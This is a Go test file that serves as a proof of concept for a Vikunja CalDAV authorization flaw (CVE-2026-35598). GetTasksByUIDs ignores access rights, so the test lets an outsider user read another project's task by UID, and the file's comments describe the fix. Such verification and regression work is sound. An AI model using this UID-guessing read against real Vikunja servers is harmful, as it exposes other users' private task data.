package models

import (
	"fmt"
	"testing"

	"code.vikunja.io/api/pkg/db"
	"code.vikunja.io/api/pkg/user"
)

// PoC for CVE-2026-35598 / GHSA-48ch-p4gq-x46x (missing authorization on CalDAV
// task read). GetTasksByUIDs accepts a web.Auth parameter but never uses it to
// filter by project access: it runs a global "uid IN (...)" query. Any
// authenticated CalDAV user who knows/guesses a task UID can read a task from
// any project. The fix adds .And(accessibleProjectIDsSubquery(a, ...)) so tasks
// in projects the auth cannot access are filtered out.
func TestPocOracleGetTasksByUIDsNoAuthz(t *testing.T) {
	db.LoadAndAssertFixtures(t)
	s := db.NewSession()
	defer s.Close()

	// user 6 has NO access to project 36, where task UID "uid-caldav-test"
	// (task id 40, owned by user 15) lives.
	outsider := &user.User{ID: 6}
	tasks, err := GetTasksByUIDs(s, []string{"uid-caldav-test"}, outsider)
	if err != nil {
		t.Fatalf("GetTasksByUIDs error: %v", err)
	}

	if len(tasks) > 0 {
		fmt.Printf("unauthorized user 6 read %d task(s) by UID; e.g. id=%d title=%q (project %d)\n",
			len(tasks), tasks[0].ID, tasks[0].Title, tasks[0].ProjectID)
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
	} else {
		fmt.Println("unauthorized user received no tasks")
		fmt.Println("POC_BLOCKED")
	}
}
